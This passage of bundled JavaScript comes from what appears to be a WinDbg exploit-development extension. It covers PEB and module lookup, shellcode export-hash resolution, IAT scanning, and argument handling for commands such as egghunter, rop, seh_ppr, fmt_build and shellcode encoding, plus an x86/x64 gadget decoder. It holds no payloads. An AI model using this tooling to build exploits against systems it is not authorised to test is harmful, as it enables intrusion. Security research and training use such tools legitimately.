        return { kind: "not_found", name };
      }
      const bestScore = Math.min(...scored.map((entry) => entry.score));
      const candidates2 = scored.filter((entry) => entry.score === bestScore).map((entry) => entry.module).sort((a, b) => a.base < b.base ? -1 : 1);
      if (candidates2.length === 1) {
        return { kind: "ok", module: candidates2[0] };
      }
      return { kind: "ambiguous", candidates: candidates2 };
    }
    findMainModule() {
      var _a, _b, _c, _d, _e, _f;
      const modules = this.readModules();
      if (modules.length === 0) {
        return { kind: "not_found", name: "<main-executable>" };
      }
      const process = host;
      const executablePath = ((_d = (_c = (_a = process.currentProcess) == null ? void 0 : _a.ExecutablePath) != null ? _c : (_b = process.currentProcess) == null ? void 0 : _b.Path) != null ? _d : "").toLowerCase();
      const processName = ((_f = (_e = process.currentProcess) == null ? void 0 : _e.Name) != null ? _f : "").toLowerCase();
      if (executablePath) {
        const byPath = modules.find((module) => module.path.toLowerCase() === executablePath);
        if (byPath) {
          return { kind: "ok", module: byPath };
        }
      }
      if (processName) {
        const normalized = processName.endsWith(".exe") ? processName : `${processName}.exe`;
        const byName = modules.find((module) => module.name.toLowerCase() === normalized);
        if (byName) {
          return { kind: "ok", module: byName };
        }
      }
      return { kind: "ok", module: modules[0] };
    }
    getPebAddress() {
      var _a, _b, _c, _d, _e, _f, _g;
      const hostAny = host;
      const fromPseudo = tryToBigInt((_e = (_d = (_c = (_b = (_a = hostAny.namespace) == null ? void 0 : _a.Debugger) == null ? void 0 : _b.State) == null ? void 0 : _c.PseudoRegisters) == null ? void 0 : _d.General) == null ? void 0 : _e.peb);
      if (fromPseudo && fromPseudo !== BigInt(0)) {
        return fromPseudo;
      }
      const fromProcess = tryToBigInt((_g = (_f = hostAny.currentProcess) == null ? void 0 : _f.Environment) == null ? void 0 : _g.EnvironmentBlock);
      if (fromProcess && fromProcess !== BigInt(0)) {
        return fromProcess;
      }
      return void 0;
    }
    readModules() {
      var _a;
      const hostAny = host;
      const source = (_a = hostAny.currentProcess) == null ? void 0 : _a.Modules;
      const items = toArray2(source);
      return items.map((entry) => {
        var _a2, _b, _c, _d, _e, _f;
        const moduleAny = entry;
        const rawName = (_a2 = moduleAny.Name) != null ? _a2 : "<unknown>";
        const path = (_b = moduleAny.Path) != null ? _b : rawName;
        const name = moduleBasename(rawName);
        const base = (_e = tryToBigInt((_d = (_c = moduleAny.BaseAddress) != null ? _c : moduleAny.Base) != null ? _d : moduleAny.Address)) != null ? _e : BigInt(0);
        let end = tryToBigInt(moduleAny.EndAddress);
        const sizeFromModule = tryToBigInt((_f = moduleAny.Size) != null ? _f : moduleAny.Length);
        if (!end && sizeFromModule && sizeFromModule > BigInt(0)) {
          end = base + sizeFromModule;
        }
        if (!end) {
          end = base;
        }
        const size = end > base ? end - base : BigInt(0);
        return {
          name,
          path,
          base,
          end,
          size
        };
      }).filter((module) => module.base !== BigInt(0)).sort((a, b) => a.base < b.base ? -1 : 1);
    }
    collectPageProtections(module) {
      var _a;
      const counts = /* @__PURE__ */ new Map();
      const pageSize = BigInt(4096);
      for (let page = module.base; page < module.end; page += pageSize) {
        const protect = this.readPageProtection(page);
        counts.set(protect, ((_a = counts.get(protect)) != null ? _a : 0) + 1);
      }
      return counts;
    }
    readPageProtection(address) {
      const output = executeDebuggerCommand(`!vprot ${formatAddress(address, this.pointerSize)}`);
      const parsed = parseProtectFromVprot(output);
      if (parsed !== void 0) {
        return parsed;
      }
      throw new Error(`Unable to parse !vprot output for ${formatAddress(address, this.pointerSize)}.`);
    }
    isExecutableProtect(protect) {
      return (protect & 255) === 16 || (protect & 255) === 32 || (protect & 255) === 64 || (protect & 255) === 128;
    }
    moduleCandidatesRows(candidates2) {
      return candidates2.map((module) => ({
        Base: toDmlAddress(module.base, "db"),
        End: toDmlAddress(module.end, "db"),
        Name: module.name,
        Path: module.path
      }));
    }
    lookupFailureRows(lookup) {
      if (lookup.kind === "ambiguous") {
        return this.moduleCandidatesRows(lookup.candidates);
      }
      if (lookup.kind === "not_found") {
        return this.errorRows(`No module matches "${lookup.name}".`);
      }
      return this.errorRows(`Unexpected successful module lookup for "${lookup.module.name}".`);
    }
    errorRows(message) {
      return [{ Error: message }];
    }
  };
  function toArray2(value) {
    if (Array.isArray(value)) {
      return value;
    }
    if (value && typeof value[Symbol.iterator] === "function") {
      try {
        return Array.from(value);
      } catch (_error) {
        return [];
      }
    }
    return [];
  }
  function tryToBigInt(value) {
    var _a;
    if (typeof value === "bigint") {
      return value;
    }
    if (typeof value === "number" && Number.isFinite(value)) {
      return BigInt(Math.max(0, Math.trunc(value)));
    }
    if (typeof value === "string") {
      const text = value.trim();
      if (/^0x[0-9a-f]+$/i.test(text)) {
        return BigInt(text);
      }
      if (/^[0-9a-f]+$/i.test(text)) {
        return BigInt(`0x${text}`);
      }
      if (/^[0-9]+$/.test(text)) {
        return BigInt(text);
      }
      return void 0;
    }
    if (!value || typeof value !== "object") {
      return void 0;
    }
    const addressed = value;
    const fromAddress = tryToBigInt((_a = addressed.address) != null ? _a : addressed.Address);
    if (fromAddress !== void 0) {
      return fromAddress;
    }
    const valueOf = value.valueOf;
    if (typeof valueOf === "function") {
      const unwrapped = valueOf.call(value);
      if (unwrapped !== value) {
        const parsed = tryToBigInt(unwrapped);
        if (parsed !== void 0) {
          return parsed;
        }
      }
    }
    const asString = value.toString;
    if (typeof asString === "function") {
      return tryToBigInt(asString.call(value));
    }
    return void 0;
  }
  function readAsciiString2(address, maxLength) {
    const chars = [];
    const chunkSize = 64;
    for (let offset = 0; offset < maxLength; offset += chunkSize) {
      const length = Math.min(chunkSize, maxLength - offset);
      const bytes = tryReadMemory(address + BigInt(offset), length);
      if (!bytes || bytes.length === 0) {
        if (chars.length > 0) {
          break;
        }
        throw new Error(`Unable to read ASCII string at 0x${address.toString(16).toUpperCase()}.`);
      }
      for (let i = 0; i < bytes.length; i += 1) {
        const ch = bytes[i];
        if (ch === 0) {
          return chars.join("");
        }
        chars.push(String.fromCharCode(ch));
      }
    }
    return chars.join("");
  }
  function toDmlAddress(address, command2) {
    const hex4 = `0x${address.toString(16).toUpperCase()}`;
    return `<link cmd="${command2} ${hex4}">${hex4}</link>`;
  }
  function toDmlModule(name) {
    var _a;
    const fileName = (_a = name.replace(/\\/g, "/").split("/").pop()) != null ? _a : "";
    const moduleName = fileName.replace(/\.[^.]+$/, "");
    if (!moduleName || !/^[A-Za-z0-9_.$?-]+$/.test(moduleName)) {
      return name;
    }
    return toDmlText(name, `lmv m ${moduleName}`);
  }
  function toDmlSymbol(moduleName, symbol) {
    var _a;
    if (symbol === "<ordinal>" || !/^[A-Za-z0-9_?$@.]+$/.test(symbol)) {
      return symbol;
    }
    const fileName = (_a = moduleName.replace(/\\/g, "/").split("/").pop()) != null ? _a : "";
    const moduleToken = fileName.replace(/\.[^.]+$/, "");
    if (!moduleToken || !/^[A-Za-z0-9_.$?-]+$/.test(moduleToken)) {
      return symbol;
    }
    return toDmlText(symbol, `x ${moduleToken}!${symbol}`);
  }
  function toDmlText(label, command2) {
    const escapedLabel = label.replace(/&/g, "&amp;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
    return `<link cmd="${command2}">${escapedLabel}</link>`;
  }
  function machineToString(machine) {
    switch (machine) {
      case 332:
        return "x86";
      case 34404:
        return "x64";
      default:
        return "unknown";
    }
  }
  function normalizeNeedle(value) {
    if (!value) {
      return "";
    }
    return value.trim().toLowerCase();
  }
  function formatError(error2) {
    if (error2 instanceof Error && error2.message) {
      return error2.message;
    }
    return String(error2);
  }
  function parseHashValue(value) {
    if (typeof value === "number") {
      return Number.isFinite(value) ? value >>> 0 : void 0;
    }
    if (typeof value === "bigint") {
      return Number(value & BigInt(4294967295));
    }
    const text = value.trim().toLowerCase();
    if (!text) {
      return void 0;
    }
    const parsed = text.startsWith("0x") ? parseInt(text, 16) : parseInt(text, 10);
    if (Number.isNaN(parsed)) {
      return void 0;
    }
    return parsed >>> 0;
  }
  function moduleBasename(value) {
    const normalized = value.trim();
    if (!normalized) {
      return "<unknown>";
    }
    const parts = normalized.split(/[\\/]+/);
    return parts[parts.length - 1] || normalized;
  }
  function moduleNameMatches(name, requested) {
    const normalize = (value) => value.trim().toLowerCase().replace(/\.dll$/, "");
    return normalize(name) === normalize(requested);
  }
  function parseApiSpec(value) {
    const trimmed = value.trim();
    if (!trimmed) return void 0;
    const parts = trimmed.split("!");
    if (parts.length === 1) return { symbol: parts[0].trim() || "" };
    if (parts.length === 2 && parts[0].trim() && parts[1].trim()) {
      return { module: parts[0].trim(), symbol: parts[1].trim() };
    }
    return void 0;
  }
  function createShellcodeNamespace() {
    const helper = new ShellcodeHelper();
    const helperHelp = (name) => {
      const entry = findHelpEntry(name);
      return renderAndReturn(`Help: ${name}`, entry ? helpRows(entry) : [{ Error: `Unknown helper '${name}'.` }]);
    };
    const wantsHelp = (value) => value === "help";
    const parseBadchars = (value) => {
      if (!value || typeof value !== "string") return [];
      return value.split(/[\s,]+/).filter(Boolean).map((tok) => parseInt(tok, 16)).filter((n) => Number.isFinite(n) && n >= 0 && n <= 255);
    };
    const renderAndReturn = (title, rows) => {
      if (rows.length === 0) {
        return toDxResult(title, rows);
      }
      section(title);
      if (rows.length > 0 && "Error" in rows[0]) {
        error(rows[0].Error);
        return toDxResult(title, rows);
      }
      const maxPrintedRows = title === "sc.exports" || title === "sc.hashes" ? 100 : 200;
      const printedRows = rows.length > maxPrintedRows ? rows.slice(0, maxPrintedRows) : rows;
      const keys = title === "sc.modules" ? ["Base", "End", "Size", "Name"] : [...new Set(printedRows.flatMap((row) => Object.keys(row)))];
      table(keys.map((key2) => ({ key: key2, header: key2 })), printedRows);
      if (printedRows.length < rows.length) {
        info(`Showing first ${printedRows.length} of ${rows.length} rows. Use a filter argument to narrow output; full rows remain available under .rows.`);
      }
      return toDxResult(title, rows);
    };
    return {
      peb: (help) => wantsHelp(help) ? helperHelp("sc.peb") : renderAndReturn("sc.peb", helper.peb()),
      modules: (help) => wantsHelp(help) ? helperHelp("sc.modules") : renderAndReturn("sc.modules", helper.modules()),
      module_pages: (name) => wantsHelp(name) ? helperHelp("sc.module_pages") : renderAndReturn("sc.module_pages", helper.modulePages(name)),
      page_summary: (name) => wantsHelp(name) ? helperHelp("sc.page_summary") : renderAndReturn("sc.page_summary", helper.pageSummary(name)),
      base: (name) => wantsHelp(name) ? helperHelp("sc.base") : renderAndReturn("sc.base", helper.base(name)),
      pe: (name) => wantsHelp(name) ? helperHelp("sc.pe") : renderAndReturn("sc.pe", helper.pe(name)),
      exports: (name, filter) => wantsHelp(name) ? helperHelp("sc.exports") : renderAndReturn("sc.exports", helper.exports(name, filter)),
      resolve: (module, symbol) => wantsHelp(module) ? helperHelp("sc.resolve") : renderAndReturn("sc.resolve", helper.resolve(module, symbol)),
      hashes: (module, algorithm) => wantsHelp(module) ? helperHelp("sc.hashes") : renderAndReturn("sc.hashes", helper.hashes(module, algorithm)),
      hash: (name, algorithm) => wantsHelp(name) ? helperHelp("sc.hash") : renderAndReturn("sc.hash", helper.hash(name, algorithm)),
      hashresolve: (module, hashValue, algorithm) => wantsHelp(module) ? helperHelp("sc.hashresolve") : renderAndReturn("sc.hashresolve", helper.hashresolve(module, hashValue, algorithm)),
      algorithms: (help) => wantsHelp(help) ? helperHelp("sc.algorithms") : renderAndReturn("sc.algorithms", helper.algorithms()),
      exportdir: (module) => wantsHelp(module) ? helperHelp("sc.exportdir") : renderAndReturn("sc.exportdir", helper.exportdir(module)),
      export: (module, symbol) => wantsHelp(module) ? helperHelp("sc.export") : renderAndReturn("sc.export", helper.export(module, symbol)),
      exportat: (module, ordinalIndex) => wantsHelp(module) ? helperHelp("sc.exportat") : renderAndReturn("sc.exportat", helper.exportat(module, ordinalIndex)),
      exportwalk: (module, symbol, verbose) => wantsHelp(module) ? helperHelp("sc.exportwalk") : renderAndReturn("sc.exportwalk", helper.exportwalk(module, symbol, verbose)),
      iat: (module, filter) => wantsHelp(module) ? helperHelp("sc.iat") : renderAndReturn("sc.iat", helper.iat(module, filter)),
      iat_find: (symbol) => wantsHelp(symbol) ? helperHelp("sc.iat_find") : renderAndReturn("sc.iat_find", helper.iat_find(symbol)),
      iat_scan: (badchars) => wantsHelp(badchars) ? helperHelp("sc.iat_scan") : renderAndReturn("sc.iat_scan", helper.iat_scan(parseBadchars(badchars))),
      iat_ptr: (module, symbol) => wantsHelp(module) ? helperHelp("sc.iat_ptr") : renderAndReturn("sc.iat_ptr", helper.iat_ptr(module, symbol)),
      api_plan: (target, badchars = []) => helper.apiPlan(target, badchars)
    };
  }

  // src/commands/invocation.ts
  function parseScanLivePositionalArgs(args) {
    const result3 = { module: args[0] };
    result3.badchars = parseHexByteList(args[1]);
    if (typeof args[2] === "number") {
      result3.maxPerPattern = args[2];
      result3.append = args[3];
      result3.maxInstructionsPerGadget = args[4];
    } else {
      result3.append = args[2];
      result3.maxPerPattern = args[3];
      result3.maxInstructionsPerGadget = args[4];
    }
    result3.maxBackwardGadgets = args[5];
    return result3;
  }
  function isPlainObject(value) {
    return typeof value === "object" && value !== null && !Array.isArray(value);
  }
  function parseRegisterList(value) {
    const raw = Array.isArray(value) ? value.map((v) => String(v)) : typeof value === "string" ? value.split(/[,\s]+/) : [];
    return raw.map((r) => r.trim().toLowerCase()).filter((r) => r.length > 0);
  }
  function parseRegisterTargets(value) {
    const targets = {};
    if (isPlainObject(value)) {
      for (const [key2, raw] of Object.entries(value)) {
        const n = Number(raw);
        if (Number.isFinite(n)) targets[key2.trim().toLowerCase()] = n >>> 0;
      }
      return targets;
    }
    if (typeof value === "string") {
      for (const pair of value.split(/[\s,;]+/).filter((p) => p.length > 0)) {
        const match = /^([a-zA-Z]+)\s*[=:]\s*(.+)$/.exec(pair);
        if (!match) continue;
        const reg = match[1].trim().toLowerCase();
        const raw = match[2].trim();
        const n = /^0x[0-9a-fA-F]+$/.test(raw) ? parseInt(raw, 16) : Number(raw);
        if (Number.isFinite(n)) targets[reg] = n >>> 0;
      }
    }
    return targets;
  }
  function parseHexByteList(value) {
    if (Array.isArray(value)) {
      return value;
    }
    if (typeof value !== "string") {
      return value;
    }
    const tokens = value.split(/[,\s]+/).filter((token) => token.length > 0);
    if (tokens.length === 0) {
      return [];
    }
    const parsed = [];
    for (const token of tokens) {
      if (/^[0-9a-fA-F]{2}$/.test(token)) {
        parsed.push(parseInt(token, 16));
        continue;
      }
      if (/^[0-9a-fA-F]+$/.test(token) && token.length % 2 === 0) {
        for (let i = 0; i < token.length; i += 2) {
          parsed.push(parseInt(token.slice(i, i + 2), 16));
        }
        continue;
      }
      return value;
    }
    return parsed;
  }
  function normalizeInvocation(commandName, args) {
    if (args.length === 0 || args.length === 1 && args[0] === void 0) {
      return {};
    }
    if (args.length === 1 && isPlainObject(args[0])) {
      return args[0];
    }
    switch (commandName) {
      case "help":
        return { command: args[0], mode: args[1] };
      case "pattern_create":
        return { length: args[0], type: args[1] };
      case "pattern_offset":
        return { value: args[0], type: args[1] };
      case "badchars":
        return { address: args[0], exclude: parseHexByteList(args[1]) };
      case "badchar_array":
        return { exclude: parseHexByteList(args[0]) };
      case "badchar_find":
        return {
          address: args[0],
          exclude: parseHexByteList(args[1]),
          windowBytes: args[2],
          minRun: args[3]
        };
      case "egghunter":
        return { tag: args[0], mode: args[1], wow64: args[2], badchars: parseHexByteList(args[3]) };
      case "exploit":
        return { mode: args[0], tag: args[1], offset: args[2], address: args[3] };
      case "modules":
        return { filter: args[0] };
      case "code_caves":
        return { module: args[0], minSize: args[1], maxResults: args[2], badChars: args[3], capability: args[4] };
      case "math":
        return { value: args[0], bits: args[1] };
      case "str_read":
        return { address: args[0], max: args[1], encoding: args[2] };
      case "str_find":
        return { text: args[0], module: args[1], encoding: args[2], maxResults: args[3] };
      case "str_refs":
        return { target: args[0], module: args[1], encoding: args[2], maxResults: args[3] };
      case "str_bytes":
        return { text: args[0], encoding: args[1], terminator: args[2], exclude: parseHexByteList(args[3]) };
      case "rop":
      case "rop_suggest":
      case "pivots":
      case "retn":
      case "add_esp":
        return commandName === "rop_suggest" ? {
          module: args[0],
          maxResults: args[1],
          executableOnly: args[2],
          mode: args[3],
          engine: args[4]
        } : {
          module: args[0],
          maxResults: args[1],
          executableOnly: args[2],
          mode: args[3]
        };
      case "nop":
        return { length: args[0], byte: args[1] };
      case "rop_template":
        return { api: args[0], module: args[1] };
      case "fmt_build":
        return {
          writes: [{ addr: args[0], value: args[1] }],
          argIndex: args[2],
          width: args[3],
          exclude: parseHexByteList(args[4]),
          prefix: args[5]
        };
      case "fmt_offset":
        return { marker: args[0], count: args[1], firstArg: args[2] };
      case "fmt_inspect":
        return { family: args[0], formatArgOffset: args[1], max: args[2] };
      case "encode":
        return {
          shellcode: args[0],
          exclude: parseHexByteList(args[1]),
          key: args[2]
        };
      case "find_bytes":
        return {
          module: args[0],
          bytes: parseHexByteList(args[1]),
          maxResults: args[2],
          executableOnly: args[3],
          mode: args[4]
        };
      case "find_stack_bytes":
        return {
          bytes: parseHexByteList(args[0]),
          maxResults: args[1],
          stackBytes: args[2],
          mode: args[3]
        };
      case "find_mem_bytes":
        return {
          address: args[0],
          length: args[1],
          bytes: parseHexByteList(args[2]),
          maxResults: args[3]
        };
      case "find_ptr":
        return {
          instruction: args[0],
          module: args[1],
          badchars: parseHexByteList(args[2]),
          maxResults: args[3],
          executableOnly: args[4]
        };
      case "reload":
      case "seh":
        return {};
      case "seh_ppr":
        return {
          module: args[0],
          exclude: parseHexByteList(args[1]),
          maxResults: args[2],
          executableOnly: args[3],
          mode: args[4]
        };
      case "stackmap":
        return {
          depth: args[0],
          patternLength: args[1]
        };
      case "triage":
        return {
          patternLength: args[0],
          badchars: parseHexByteList(args[1]),
          module: args[2],
          stackBytes: args[3]
        };
      case "memory":
      case "landing":
        return { address: args[0] };
      case "leak_classify":
        return { value: args[0] };
      case "leak_scan":
        return { address: args[0], length: args[1] };
      case "leak_analyze":
        return { text: args[0] };
      case "leak_base":
        return { pointer: args[0], rva: args[1] };
      default:
        return { value: args[0] };
    }
  }

  // src/core/backward_scanner.ts
  var REG_NAMES = ["eax", "ecx", "edx", "ebx", "esp", "ebp", "esi", "edi"];
  var BYTE_REG_NAMES = ["al", "cl", "dl", "bl", "ah", "ch", "dh", "bh"];
  var REG64 = ["rax", "rcx", "rdx", "rbx", "rsp", "rbp", "rsi", "rdi", "r8", "r9", "r10", "r11", "r12", "r13", "r14", "r15"];
  var REG32_X64 = ["eax", "ecx", "edx", "ebx", "esp", "ebp", "esi", "edi", "r8d", "r9d", "r10d", "r11d", "r12d", "r13d", "r14d", "r15d"];
  var BYTE_REG_X64_REX = ["al", "cl", "dl", "bl", "spl", "bpl", "sil", "dil", "r8b", "r9b", "r10b", "r11b", "r12b", "r13b", "r14b", "r15b"];
  var BYTE_REG_X64_NOREX = ["al", "cl", "dl", "bl", "ah", "ch", "dh", "bh"];
  var X86_CTX = { arch: "x86", rexW: false, rexR: false, rexX: false, rexB: false, rexPresent: false };
  function gpReg(index, width, ctx) {
    if (ctx.arch !== "x64") {
      return (width === 8 ? BYTE_REG_NAMES : REG_NAMES)[index];
    }
    if (width === 64) return REG64[index];
    if (width === 8) return (ctx.rexPresent ? BYTE_REG_X64_REX : BYTE_REG_X64_NOREX)[index];
    return REG32_X64[index];
  }
  function addrReg(index, ctx) {
    return ctx.arch === "x64" ? REG64[index] : REG_NAMES[index];
  }
  var ALU_REG_OPCODES = [
    { opcode: 1, name: "add", form: "rm" },
    { opcode: 3, name: "add", form: "reg" },
    { opcode: 9, name: "or", form: "rm" },
    { opcode: 11, name: "or", form: "reg" },
    { opcode: 17, name: "adc", form: "rm" },
    { opcode: 19, name: "adc", form: "reg" },
    { opcode: 25, name: "sbb", form: "rm" },
    { opcode: 27, name: "sbb", form: "reg" },
    { opcode: 33, name: "and", form: "rm" },
    { opcode: 35, name: "and", form: "reg" },
    { opcode: 41, name: "sub", form: "rm" },
    { opcode: 43, name: "sub", form: "reg" },
    { opcode: 49, name: "xor", form: "rm" },
    { opcode: 51, name: "xor", form: "reg" },
    { opcode: 57, name: "cmp", form: "rm" },
    { opcode: 59, name: "cmp", form: "reg" },
    { opcode: 133, name: "test", form: "rm" },
    { opcode: 135, name: "xchg", form: "rm" },
    { opcode: 136, name: "mov", form: "rm", width: 8 },
    { opcode: 137, name: "mov", form: "rm", width: 32 },
    { opcode: 138, name: "mov", form: "reg", width: 8 },
    { opcode: 139, name: "mov", form: "reg", width: 32 }
  ];
  var ALU_EAX_IMM32 = [
    { opcode: 5, name: "add" },
    { opcode: 13, name: "or" },
    { opcode: 21, name: "adc" },
    { opcode: 29, name: "sbb" },
    { opcode: 37, name: "and" },
    { opcode: 45, name: "sub" },
    { opcode: 53, name: "xor" }
  ];
  var GRP1_NAMES = ["add", "or", "adc", "sbb", "and", "sub", "xor", "cmp"];
  var FPU_D9_MNEMONICS = {
    224: "fchs",
    225: "fabs",
    228: "ftst",
    229: "fxam",
    232: "fld1",
    233: "fldl2t",
    234: "fldl2e",
    235: "fldpi",
    236: "fldlg2",
    237: "fldln2",
    238: "fldz",
    240: "f2xm1",
    241: "fyl2x",
    242: "fptan",
    243: "fpatan",
    244: "fxtract",
    245: "fprem1",
    246: "fdecstp",
    247: "fincstp",
    248: "fprem",
    249: "fyl2xp1",
    250: "fsqrt",
    251: "fsincos",
    252: "frndint",
    253: "fscale",
    254: "fsin",
    255: "fcos"
  };
  function formatHex(value) {
    return `0x${(value >>> 0).toString(16)}`;
  }
  function signedByte(value) {
    return value > 127 ? value - 256 : value;
  }
  function signedDword(bytes, offset) {
    if (offset + 3 >= bytes.length) return void 0;
    return bytes[offset] | bytes[offset + 1] << 8 | bytes[offset + 2] << 16 | bytes[offset + 3] << 24 | 0;
  }
  function formatDisplacement(value) {
    if (value === 0) return "";
    return value < 0 ? `-0x${(-value).toString(16)}` : `+0x${value.toString(16)}`;
  }
  function decodeModRM(bytes, offset, width = 32, ctx = X86_CTX) {
    if (offset >= bytes.length) return void 0;
    const modrm = bytes[offset];
    const mod = modrm >> 6;
    const reg = modrm >> 3 & 7 | (ctx.rexR ? 8 : 0);
    const rmField = modrm & 7;
    if (mod === 3) return { reg, rm: rmField | (ctx.rexB ? 8 : 0), length: 1 };
    let cursor = offset + 1;
    let base;
    let index;
    let scale = 1;
    let displacement = 0;
    let hasDisplacement = false;
    if (rmField === 4) {
      if (cursor >= bytes.length) return void 0;
      const sib = bytes[cursor++];
      scale = 1 << (sib >> 6);
      const indexId = sib >> 3 & 7;
      const baseId = sib & 7;
      if (indexId !== 4 || ctx.rexX) index = addrReg(indexId | (ctx.rexX ? 8 : 0), ctx);
      if (!(mod === 0 && baseId === 5)) base = addrReg(baseId | (ctx.rexB ? 8 : 0), ctx);
      if (mod === 0 && baseId === 5) {
        const value = signedDword(bytes, cursor);
        if (value === void 0) return void 0;
        displacement = value;
        hasDisplacement = true;
        cursor += 4;
      }
    } else if (mod === 0 && rmField === 5) {
      const value = signedDword(bytes, cursor);
      if (value === void 0) return void 0;
      displacement = value;
      hasDisplacement = true;
      cursor += 4;
      if (ctx.arch === "x64") base = "rip";
    } else {
      base = addrReg(rmField | (ctx.rexB ? 8 : 0), ctx);
    }
    if (mod === 1) {
      if (cursor >= bytes.length) return void 0;
      displacement = signedByte(bytes[cursor++]);
      hasDisplacement = true;
    } else if (mod === 2) {
      const value = signedDword(bytes, cursor);
      if (value === void 0) return void 0;
      displacement = value;
      hasDisplacement = true;
      cursor += 4;
    }
    const terms = [];
    if (base) terms.push(base);
    if (index) terms.push(scale === 1 ? index : `${index}*${scale}`);
    let expression = terms.join("+");
    if (hasDisplacement || !expression) {
      if (!expression) expression = formatHex(displacement);
      else expression += formatDisplacement(displacement);
    }
    const sizeLabel = width === 8 ? "byte" : width === 64 ? "qword" : "dword";
    return { reg, memory: `${sizeLabel} [${expression}]`, length: cursor - offset };
  }
  function tryDecodeInsn(bytes, offset, arch = "x86") {
    if (offset >= bytes.length) return void 0;
    let opcodeOffset = offset;
    let ctx = X86_CTX;
    if (arch === "x64") {
      const pfx = bytes[opcodeOffset];
      if (pfx >= 64 && pfx <= 79) {
        opcodeOffset += 1;
        if (opcodeOffset >= bytes.length) return void 0;
        ctx = {
          arch: "x64",
          rexW: (pfx & 8) !== 0,
          rexR: (pfx & 4) !== 0,
          rexX: (pfx & 2) !== 0,
          rexB: (pfx & 1) !== 0,
          rexPresent: true
        };
      } else {
        ctx = { arch: "x64", rexW: false, rexR: false, rexX: false, rexB: false, rexPresent: false };
      }
    }
    const decoded = decodeOpcode(bytes, opcodeOffset, ctx);
    if (!decoded) return void 0;
    return { length: opcodeOffset - offset + decoded.length, mnemonic: decoded.mnemonic };
  }
  function decodeOpcode(bytes, offset, ctx) {
    if (offset >= bytes.length) return void 0;
    const b0 = bytes[offset];
    const isX64 = ctx.arch === "x64";
    const w = ctx.rexW ? 64 : 32;
    const ext = (lo3, bit) => lo3 | (bit ? 8 : 0);
    if (!isX64) {
      if (b0 >= 64 && b0 <= 71) return { length: 1, mnemonic: `inc ${REG_NAMES[b0 - 64]}` };
      if (b0 >= 72 && b0 <= 79) return { length: 1, mnemonic: `dec ${REG_NAMES[b0 - 72]}` };
      if (b0 === 96) return { length: 1, mnemonic: "pushad" };
      if (b0 === 97) return { length: 1, mnemonic: "popad" };
    }
    if (b0 >= 80 && b0 <= 87) return { length: 1, mnemonic: `push ${gpReg(ext(b0 - 80, ctx.rexB), isX64 ? 64 : 32, ctx)}` };
    if (b0 >= 88 && b0 <= 95) return { length: 1, mnemonic: `pop ${gpReg(ext(b0 - 88, ctx.rexB), isX64 ? 64 : 32, ctx)}` };
    if (b0 === 144 && !ctx.rexPresent) return { length: 1, mnemonic: "nop" };
    if (b0 >= 144 && b0 <= 151) {
      const acc = gpReg(0, w, ctx);
      return { length: 1, mnemonic: `xchg ${acc}, ${gpReg(ext(b0 - 144, ctx.rexB), w, ctx)}` };
    }
    if (b0 === 201) return { length: 1, mnemonic: "leave" };
    if (b0 === 248) return { length: 1, mnemonic: "clc" };
    if (b0 === 249) return { length: 1, mnemonic: "stc" };
    if (b0 === 104) {
      const immediate = signedDword(bytes, offset + 1);
      if (immediate === void 0) return void 0;
      return { length: 5, mnemonic: `push ${formatHex(immediate)}` };
    }
    if (b0 === 106) {
      if (offset + 1 >= bytes.length) return void 0;
      return { length: 2, mnemonic: `push ${formatHex(signedByte(bytes[offset + 1]))}` };
    }
    if (b0 >= 184 && b0 <= 191) {
      const reg = ext(b0 - 184, ctx.rexB);
      if (ctx.rexW) {
        if (offset + 8 >= bytes.length) return void 0;
        let hex4 = "";
        for (let i = 7; i >= 0; i--) hex4 += bytes[offset + 1 + i].toString(16).padStart(2, "0");
        hex4 = hex4.replace(/^0+(?=.)/, "");
        return { length: 9, mnemonic: `mov ${gpReg(reg, 64, ctx)}, 0x${hex4}` };
      }
      const immediate = signedDword(bytes, offset + 1);
      if (immediate === void 0) return void 0;
      return { length: 5, mnemonic: `mov ${gpReg(reg, 32, ctx)}, ${formatHex(immediate)}` };
    }
    if (offset + 1 >= bytes.length) return void 0;
    const b1 = bytes[offset + 1];
    for (const entry of ALU_REG_OPCODES) {
      if (b0 === entry.opcode) {
        const width = entry.width === 8 ? 8 : w;
        const decoded = decodeModRM(bytes, offset + 1, width, ctx);
        if (!decoded) return void 0;
        if (decoded.rm !== void 0) {
          const rmName = gpReg(decoded.rm, width, ctx);
          const regName2 = gpReg(decoded.reg, width, ctx);
          const dst2 = entry.form === "rm" ? rmName : regName2;
          const src2 = entry.form === "rm" ? regName2 : rmName;
          return { length: 1 + decoded.length, mnemonic: `${entry.name} ${dst2}, ${src2}` };
        }
        if (entry.name !== "xchg" && entry.name !== "mov") return void 0;
        if (!decoded.memory) return void 0;
        const regName = gpReg(decoded.reg, width, ctx);
        const dst = entry.form === "rm" ? decoded.memory : regName;
        const src = entry.form === "rm" ? regName : decoded.memory;
        return { length: 1 + decoded.length, mnemonic: `${entry.name} ${dst}, ${src}` };
      }
    }
    if (b0 === 141) {
      const decoded = decodeModRM(bytes, offset + 1, w, ctx);
      if (!(decoded == null ? void 0 : decoded.memory)) return void 0;
      return { length: 1 + decoded.length, mnemonic: `lea ${gpReg(decoded.reg, w, ctx)}, ${decoded.memory}` };
    }
    if (b0 === 247) {
      const decoded = decodeModRM(bytes, offset + 1, w, ctx);
      if (!decoded || decoded.rm === void 0) return void 0;
      const op4 = b1 >> 3 & 7;
      if (op4 === 2) return { length: 1 + decoded.length, mnemonic: `not ${gpReg(decoded.rm, w, ctx)}` };
      if (op4 === 3) return { length: 1 + decoded.length, mnemonic: `neg ${gpReg(decoded.rm, w, ctx)}` };
      return void 0;
    }
    if (b0 === 255) {
      const width = isX64 ? 64 : 32;
      const decoded = decodeModRM(bytes, offset + 1, width, ctx);
      if (!decoded) return void 0;
      const op4 = b1 >> 3 & 7;
      const operand = decoded.rm !== void 0 ? gpReg(decoded.rm, width, ctx) : decoded.memory;
      if (!operand) return void 0;
      if (op4 === 2) return { length: 1 + decoded.length, mnemonic: `call ${operand}` };
      if (op4 === 4) return { length: 1 + decoded.length, mnemonic: `jmp ${operand}` };
      return void 0;
    }
    if (b0 === 217) {
      const name = FPU_D9_MNEMONICS[b1];
      if (name) return { length: 2, mnemonic: name };
      return void 0;
    }
    if (b0 === 131) {
      if (offset + 2 >= bytes.length) return void 0;
      const decoded = decodeModRM(bytes, offset + 1, w, ctx);
      if (!decoded || decoded.rm === void 0) return void 0;
      const op4 = b1 >> 3 & 7;
      const imm8 = bytes[offset + 2];
      const signed = imm8 > 127 ? imm8 - 256 : imm8;
      const name = GRP1_NAMES[op4];
